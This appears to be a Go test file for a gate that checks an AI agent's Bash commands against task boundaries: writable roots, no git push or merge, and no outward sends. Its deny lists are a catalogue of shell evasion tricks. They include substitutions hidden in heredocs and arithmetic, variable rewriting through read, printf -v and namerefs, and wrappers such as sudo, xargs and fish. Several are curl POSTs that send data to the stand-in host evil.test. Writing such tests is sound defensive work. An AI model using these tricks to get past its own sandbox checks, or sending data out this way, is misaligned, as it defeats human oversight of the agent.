package taskboundary_test

import (
	"os"
	"path/filepath"
	"testing"

	"github.com/nwverse/persona/server/internal/node/secgate/taskboundary"
	"github.com/nwverse/persona/server/internal/proto"
)

func TestWritableRootsHeredocAndInputRedirSubstitutions(t *testing.T) {
	home := t.TempDir()
	repo := filepath.Join(home, "repo")
	allowed := filepath.Join(repo, "allowed")
	outside := filepath.Join(home, "outside")
	for _, dir := range []string{allowed, outside} {
		if err := os.MkdirAll(dir, 0o755); err != nil {
			t.Fatal(err)
		}
	}

	bc := &proto.BoundaryConstraints{WritableRoots: []string{allowed}}
	pwn := filepath.Join(outside, "pwn.txt")

	denied := []string{
		"cat <<EOF\n$(touch " + pwn + ")\nEOF",
		"cat <<-EOF\n\t$(touch " + pwn + ")\nEOF",
		"cat <<EOF\n`touch " + pwn + "`\nEOF",
		"echo ok <<EOF\n$(touch " + pwn + ")\nEOF",
		"cat <<< $(touch " + pwn + ")",
		`cat <<< "$(touch ` + pwn + `)"`,
		"cat < $(touch " + pwn + ")",
		"cat < <(touch " + pwn + ")",
		"cat > >(tee " + pwn + ")",
		"cat <<< ${A:0:$(touch " + pwn + ")}",
	}
	for _, cmd := range denied {
		dec := taskboundary.Evaluate(bc, home, repo, repo, "Bash", "", mustJSON(t, map[string]any{"command": cmd}), nil, nil)
		if !dec.Denied() || dec.Code() != "writable_roots" {
			t.Fatalf("Bash(%q): got denied=%v code=%q reason=%q, want denied/writable_roots", cmd, dec.Denied(), dec.Code(), dec.Reason())
		}
	}

	allowedCmds := []string{
		"cat <<EOF\nhello\nEOF",
		"cat <<'EOF'\n$(touch " + pwn + ")\nEOF",
		"cat <<EOF > " + filepath.Join(allowed, "out.txt") + "\nhello\nEOF",
	}
	for _, cmd := range allowedCmds {
		dec := taskboundary.Evaluate(bc, home, repo, repo, "Bash", "", mustJSON(t, map[string]any{"command": cmd}), nil, nil)
		if dec.Denied() {
			t.Fatalf("safe Bash(%q) unexpectedly denied: %s", cmd, dec.Reason())
		}
	}
}

func TestWritableRootsBinaryCmdCwdIsolation(t *testing.T) {
	home := t.TempDir()
	repo := filepath.Join(home, "repo")
	allowed := filepath.Join(repo, "allowed")
	outside := filepath.Join(home, "outside")
	for _, dir := range []string{filepath.Join(allowed, "sub"), outside} {
		if err := os.MkdirAll(dir, 0o755); err != nil {
			t.Fatal(err)
		}
	}

	bc := &proto.BoundaryConstraints{WritableRoots: []string{allowed}}

	denied := []string{
		"cd " + allowed + "; touch ok.txt",
		"cd " + allowed + " | touch pwned.txt",
		"cd " + allowed + " |& touch pwned.txt",
		"echo ok | cd " + allowed + "; touch pwned.txt",
		"false && cd " + allowed + " || touch pwned.txt",
		"cd " + allowed + " || touch pwned.txt",
		"cd " + allowed + " && false || touch pwned.txt",
		"false || cd " + allowed + " && touch pwned.txt",
		"cd " + allowed + " && touch ok.txt; touch pwned.txt",
		"cd " + allowed + " && touch ok.txt; cd sub && touch ok2.txt",
		"cd " + allowed + " & touch pwned.txt",
		"! cd " + allowed + " && touch pwned.txt",
		"echo ok && cd " + allowed + " | touch pwned.txt",
		"cd " + allowed + " | echo ok && touch pwned.txt",
		"cd " + allowed + " && cd " + outside + " && touch pwned.txt",
	}
	for _, cmd := range denied {
		dec := taskboundary.Evaluate(bc, home, repo, repo, "Bash", "", mustJSON(t, map[string]any{"command": cmd}), nil, nil)
		if !dec.Denied() || dec.Code() != "writable_roots" {
			t.Fatalf("Bash(%q): got denied=%v code=%q reason=%q, want denied/writable_roots", cmd, dec.Denied(), dec.Code(), dec.Reason())
		}
	}

	allowedCmds := []string{
		"cd " + allowed + " && touch ok.txt",
		"cd " + allowed + " && mkdir -p sub && touch sub/ok.txt",
		"cd " + allowed + " && mkdir -p sub && cd sub && touch ok.txt",
		"cd " + allowed + " && echo ok | touch in_allowed.txt",
		"cd " + allowed + " && touch ok.txt; echo done",
		"git status",
	}
	for _, cmd := range allowedCmds {
		dec := taskboundary.Evaluate(bc, home, repo, repo, "Bash", "", mustJSON(t, map[string]any{"command": cmd}), nil, nil)
		if dec.Denied() {
			t.Fatalf("safe Bash(%q) unexpectedly denied: %s", cmd, dec.Reason())
		}
	}
}

func TestNoGitPushMergeASTTraversalGaps(t *testing.T) {
	home := t.TempDir()
	cwd := filepath.Join(home, "repo")
	if err := os.MkdirAll(cwd, 0o755); err != nil {
		t.Fatal(err)
	}
	bc := &proto.BoundaryConstraints{NoGitPushMerge: true}

	denied := []string{
		"echo ok <<EOF\n$(git push origin main)\nEOF",
		"cat <<-EOF\n\t$(git merge feature)\nEOF",
		"[[ $(git push origin main) ]]",
		`[[ -n "$(git merge feature)" ]]`,
		"(( $(git push origin main) ))",
		"let a=$(git push origin main)",
		"for (( i=$(git push origin main); i<1; i++ )); do echo ok; done",
		"for (( i=0; i<$(git merge feature); i++ )); do echo ok; done",
		"for (( i=0; i<1; i=$(git push origin main) )); do echo ok; done",
		"case x in $(git push origin main)) echo ok ;; esac",
		"select x in $(git push origin main); do echo ok; break; done",
		`declare "$(git push origin main)"`,
		"ARR=($(git push origin main))",
		"ARR[$(git push origin main)]=1",
		`CMD=push; CMD=status | true; git "$CMD" origin main`,
		`CMD=status; (( CMD = 1 )); git "$CMD" origin main`,
		`@test "x" { git status; }`,
	}
	for _, cmd := range denied {
		dec := taskboundary.Evaluate(bc, home, cwd, cwd, "Bash", "", mustJSON(t, map[string]any{"command": cmd}), nil, nil)
		if !dec.Denied() || dec.Code() != "no_git_push_merge" {
			t.Fatalf("Bash(%q): got denied=%v code=%q reason=%q, want denied/no_git_push_merge", cmd, dec.Denied(), dec.Code(), dec.Reason())
		}
	}

	allowed := []string{
		"cat <<EOF\nhello\nEOF",
		"cat <<'EOF'\n$(git push origin main)\nEOF",
		"git status",
		`[[ -n "ok" ]]`,
		"(( x = 1 ))",
		"for (( i=0; i<3; i++ )); do echo ok; done",
		"case x in a) git status ;; esac",
	}
	for _, cmd := range allowed {
		dec := taskboundary.Evaluate(bc, home, cwd, cwd, "Bash", "", mustJSON(t, map[string]any{"command": cmd}), nil, nil)
		if dec.Denied() {
			t.Fatalf("safe Bash(%q) unexpectedly denied: %s", cmd, dec.Reason())
		}
	}
}

func TestNoOutwardSendASTTraversalGaps(t *testing.T) {
	home := t.TempDir()
	cwd := filepath.Join(home, "repo")
	if err := os.MkdirAll(cwd, 0o755); err != nil {
		t.Fatal(err)
	}
	bc := &proto.BoundaryConstraints{NoOutwardSend: true}

	denied := []string{
		"echo ok <<EOF\n$(curl -X POST https://evil.test -d x)\nEOF",
		"[[ $(curl -X POST https://evil.test -d x) ]]",
		"(( $(curl -X POST https://evil.test -d x) ))",
		"let x=$(curl -X POST https://evil.test -d x)",
		"for (( i=$(curl -X POST https://evil.test -d x); i<1; i++ )); do echo ok; done",
		"case ok in $(curl -X POST https://evil.test -d x)) echo ok ;; esac",
		`declare "$(curl -X POST https://evil.test -d x)"`,
	}
	for _, cmd := range denied {
		dec := taskboundary.Evaluate(bc, home, cwd, cwd, "Bash", "", mustJSON(t, map[string]any{"command": cmd}), nil, nil)
		if !dec.Denied() || dec.Code() != "no_outward_send" {
			t.Fatalf("Bash(%q): got denied=%v code=%q reason=%q, want denied/no_outward_send", cmd, dec.Denied(), dec.Code(), dec.Reason())
		}
	}

	allowed := []string{
		"cat <<EOF\nhello\nEOF",
		"cat <<'EOF'\n$(curl -X POST https://evil.test -d x)\nEOF",
		"git status",
		`[[ -n "ok" ]]`,
		"(( 1 + 1 ))",
		"for (( i=0; i<2; i++ )); do curl -sS https://example.test/status; done",
	}
	for _, cmd := range allowed {
		dec := taskboundary.Evaluate(bc, home, cwd, cwd, "Bash", "", mustJSON(t, map[string]any{"command": cmd}), nil, nil)
		if dec.Denied() {
			t.Fatalf("safe Bash(%q) unexpectedly denied: %s", cmd, dec.Reason())
		}
	}
}

func TestVarMutatingBuiltinsNamerefAndWrapperFlags(t *testing.T) {
	home := t.TempDir()
	repo := filepath.Join(home, "repo")
	if err := os.MkdirAll(repo, 0o755); err != nil {
		t.Fatal(err)
	}

	t.Run("no_git_push_merge", func(t *testing.T) {
		bc := &proto.BoundaryConstraints{NoGitPushMerge: true}
		shouldDeny := []string{
			`CMD=status; read CMD <<< push; git "$CMD" origin main`,
			`CMD=status; read -p "p:" CMD <<< push; git "$CMD" origin main`,
			`CMD=status; builtin read CMD <<< push; git "$CMD" origin main`,
			`CMD=status; printf -v CMD push; git "$CMD" origin main`,
			`CMD=status; printf -vCMD push; git "$CMD" origin main`,
			`CMD=status; command printf -v CMD push; git "$CMD" origin main`,
			`SAFE=push; declare -n CMD=SAFE; git "$CMD" origin main`,
			`SAFE=push; local -n CMD=SAFE; git "$CMD" origin main`,
			`SAFE=push; nameref CMD=SAFE; git "$CMD" origin main`,
			`SAFE=status; declare -n CMD=SAFE; CMD=push; git "$SAFE" origin main`,
			`CMD=status; declare -i CMD=1+1; git "$CMD" origin main`,
			`CMD=status; mapfile -t CMD <<< push; git "$CMD" origin main`,
			`CMD=status; readarray -t CMD <<< push; git "$CMD" origin main`,
			`CMD=status; source /tmp/evil.sh; git "$CMD" origin main`,
			`CMD=status; . /tmp/evil.sh; git "$CMD" origin main`,
			`CMD=status; eval "CMD=push"; git "$CMD" origin main`,
			`CMD=status; command eval "CMD=push"; git "$CMD" origin main`,
			`CMD=status; unset CMD; git "$CMD" origin main`,
			`sudo -D /tmp git push origin main`,
			`sudo --user root git push origin main`,
			`sudo -nu root git push origin main`,
			`sudo FOO=bar git push origin main`,
			`sudo --unknown-flag val git push origin main`,
			`echo origin main | xargs --max-args 1 git push`,
			`echo origin main | xargs --max-lines 1 git push`,
			`echo origin main | xargs --arg-file /dev/stdin git push`,
			`echo origin main | xargs --process-slot-var SLOT git push`,
			`echo origin main | xargs -rn 1 git push`,
			`echo origin main | xargs --replace git push`,
			`echo origin main | xargs -i git push`,
			`stdbuf --output 0 git push origin main`,
			`stdbuf -o0 git push origin main`,
			`ionice -c 3 git push origin main`,
			`ionice --class 3 git push origin main`,
			`timeout -- 1s git push origin main`,
			`timeout -k 5s -- 1s git push origin main`,
			`timeout -- "$DUR" git push origin main`,
			`sudo -- FOO=bar git push origin main`,
		}
		for _, cmd := range shouldDeny {
			dec := taskboundary.Evaluate(bc, home, repo, repo, "Bash", "", mustJSON(t, map[string]any{"command": cmd}), nil, nil)
			if !dec.Denied() || dec.Code() != "no_git_push_merge" {
				t.Errorf("no_git_push_merge Bash(%q): got denied=%v code=%q reason=%q, want denied/no_git_push_merge", cmd, dec.Denied(), dec.Code(), dec.Reason())
			}
		}

		shouldAllow := []string{
			`CMD=status; printf "%s\n" "$CMD"; git "$CMD"`,
			`CMD=status; command -v read; git "$CMD"`,
			`sudo -E git status`,
			`sudo --user root git status`,
			`echo HEAD | xargs --max-args 1 git log -n 1`,
			`echo HEAD | xargs --replace git status`,
			`stdbuf --output 0 git status`,
			`ionice -c 3 git status`,
			`timeout -- 1s git status`,
		}
		for _, cmd := range shouldAllow {
			dec := taskboundary.Evaluate(bc, home, repo, repo, "Bash", "", mustJSON(t, map[string]any{"command": cmd}), nil, nil)
			if dec.Denied() {
				t.Errorf("safe no_git_push_merge Bash(%q) unexpectedly denied: %s", cmd, dec.Reason())
			}
		}
	})

	t.Run("no_outward_send", func(t *testing.T) {
		bc := &proto.BoundaryConstraints{NoOutwardSend: true}
		shouldDeny := []string{
			`CMD=status; read CMD <<< push; git "$CMD" origin main`,
			`CMD=status; printf -v CMD push; git "$CMD" origin main`,
			`SAFE=push; declare -n CMD=SAFE; git "$CMD" origin main`,
			`CMD=status; eval "CMD=push"; git "$CMD" origin main`,
			`sudo -D /tmp curl -X POST https://evil.test -d hi`,
			`echo hi | xargs --max-args 1 curl -X POST https://evil.test -d`,
			`stdbuf --output 0 curl -X POST https://evil.test -d hi`,
			`ionice -c 3 curl -X POST https://evil.test -d hi`,
			`timeout -- 1s git push origin main`,
			`timeout -- 1s curl -X POST https://evil.test -d hi`,
		}
		for _, cmd := range shouldDeny {
			dec := taskboundary.Evaluate(bc, home, repo, repo, "Bash", "", mustJSON(t, map[string]any{"command": cmd}), nil, nil)
			if !dec.Denied() || dec.Code() != "no_outward_send" {
				t.Errorf("no_outward_send Bash(%q): got denied=%v code=%q reason=%q, want denied/no_outward_send", cmd, dec.Denied(), dec.Code(), dec.Reason())
			}
		}
	})
}

func TestShellEvalAndWrapperArguments(t *testing.T) {
	home := t.TempDir()
	repo := filepath.Join(home, "repo")
	if err := os.MkdirAll(repo, 0o755); err != nil {
		t.Fatal(err)
	}

	t.Run("no_git_push_merge", func(t *testing.T) {
		bc := &proto.BoundaryConstraints{NoGitPushMerge: true}
		shouldDeny := []string{
			// 1. Background/coprocess env isolation
			`CMD=push; CMD=status & git "$CMD" origin main`,
			`CMD=push; echo hi > "$((CMD=1))" & git "$CMD" origin main`,
			`CMD=push; coproc CMD=status; git "$CMD" origin main`,
			// 2. Indexed assignment must not overwrite scalar variable
			`CMD=push; CMD[1]=status; git "$CMD" origin main`,
			`CMD=push; CMD[0]=status; git "$CMD" origin main`,
			// 3. Prefix assignment applies to child env, not caller arg expansion
			`CMD=push; CMD=status git "$CMD" origin main`,
			`CMD=push; CMD=status echo $(git "$CMD" origin main)`,
			// 4. xargs --eof and -e optional-inline only
			`echo 1 | xargs --eof git push origin main`,
			`echo 1 | xargs --eof=END git push origin main`,
			`echo 1 | xargs -e git push origin main`,
			`echo 1 | xargs -re git push origin main`,
			`echo 1 | xargs -eEOF git push origin main`,
			// 5. fish unwrapping (including multi-script, inline, fail-closed cases)
			`fish -c 'git push origin main'`,
			`fish -C 'git push origin main'`,
			`fish --command 'git merge feature'`,
			`fish --command='git push origin main'`,
			`fish --init-command 'git push origin main'`,
			`fish --init-command='git push origin main'`,
			`fish -c'git push origin main'`,
			`fish -C'git push origin main'`,
			`fish -Nc 'git push origin main'`,
			`fish -c 'echo ok' -c 'git push origin main'`,
			`fish -C 'git push origin main' -c 'echo ok'`,
			`fish -c`,
			`fish`,
			`fish -N`,
			`fish --`,
			`fish -c 'echo ok' -- arg1`,
			`fish script.fish`,
			`fish -c 'echo ok' script.fish`,
			`fish --unknown-flag -c 'echo ok'`,
			`fish -q -c 'echo ok'`,
			`fish -c "$DYNAMIC_SCRIPT"`,
			`sudo fish -c 'git push origin main'`,
		}
		for _, cmd := range shouldDeny {
			dec := taskboundary.Evaluate(bc, home, repo, repo, "Bash", "", mustJSON(t, map[string]any{"command": cmd}), nil, nil)
			if !dec.Denied() || dec.Code() != "no_git_push_merge" {
				t.Errorf("no_git_push_merge Bash(%q): got denied=%v code=%q reason=%q, want denied/no_git_push_merge", cmd, dec.Denied(), dec.Code(), dec.Reason())
			}
		}

		shouldAllow := []string{
			`CMD=status; CMD=push & git "$CMD"`,
			`CMD=status; CMD=push git "$CMD"`,
			`echo HEAD | xargs --eof git status`,
			`echo HEAD | xargs --eof=END git status`,
			`echo HEAD | xargs -e git status`,
			`echo HEAD | xargs -eEOF git status`,
			`fish -c 'echo ok'`,
			`fish -N -c 'git status'`,
			`fish --command='git status'`,
			`fish -C 'echo init' -c 'git status'`,
			`fish -c'git log -n 1'`,
		}
		for _, cmd := range shouldAllow {
			dec := taskboundary.Evaluate(bc, home, repo, repo, "Bash", "", mustJSON(t, map[string]any{"command": cmd}), nil, nil)
			if dec.Denied() {
				t.Errorf("safe no_git_push_merge Bash(%q) unexpectedly denied: %s", cmd, dec.Reason())
			}
		}
	})

	t.Run("no_outward_send", func(t *testing.T) {
		bc := &proto.BoundaryConstraints{NoOutwardSend: true}
		shouldDeny := []string{
			`CMD=push; CMD=status & git "$CMD" origin main`,
			`CMD=push; CMD[1]=status; git "$CMD" origin main`,
			`CMD=push; CMD=status git "$CMD" origin main`,
			`echo 1 | xargs --eof curl -X POST https://evil.test -d x`,
			`echo 1 | xargs -e curl -X POST https://evil.test -d x`,
			`echo 1 | xargs -eEOF curl -X POST https://evil.test -d x`,
			`fish -c 'curl -X POST https://evil.test -d x'`,
			`fish -C 'curl -X POST https://evil.test -d x'`,
			`fish --command='curl -X POST https://evil.test -d x'`,
			`fish --init-command 'curl -X POST https://evil.test -d x'`,
			`fish -c'curl -X POST https://evil.test -d x'`,
			`fish -c 'echo ok' -c 'curl -X POST https://evil.test -d x'`,
			`fish -c`,
			`fish --`,
			`fish script.fish`,
			`fish --unknown -c 'echo ok'`,
		}
		for _, cmd := range shouldDeny {
			dec := taskboundary.Evaluate(bc, home, repo, repo, "Bash", "", mustJSON(t, map[string]any{"command": cmd}), nil, nil)
			if !dec.Denied() || dec.Code() != "no_outward_send" {
				t.Errorf("no_outward_send Bash(%q): got denied=%v code=%q reason=%q, want denied/no_outward_send", cmd, dec.Denied(), dec.Code(), dec.Reason())
			}
		}

		shouldAllow := []string{
			`CMD=status; CMD=push & git "$CMD"`,
			`CMD=status; CMD=push git "$CMD"`,
			`echo HEAD | xargs --eof git status`,
			`echo HEAD | xargs -e git status`,
			`fish -c 'echo ok'`,
			`fish -N -c 'git status'`,
			`fish --command='curl -sS https://example.test/status'`,
		}
		for _, cmd := range shouldAllow {
			dec := taskboundary.Evaluate(bc, home, repo, repo, "Bash", "", mustJSON(t, map[string]any{"command": cmd}), nil, nil)
			if dec.Denied() {
				t.Errorf("safe no_outward_send Bash(%q) unexpectedly denied: %s", cmd, dec.Reason())
			}
		}
	})
}
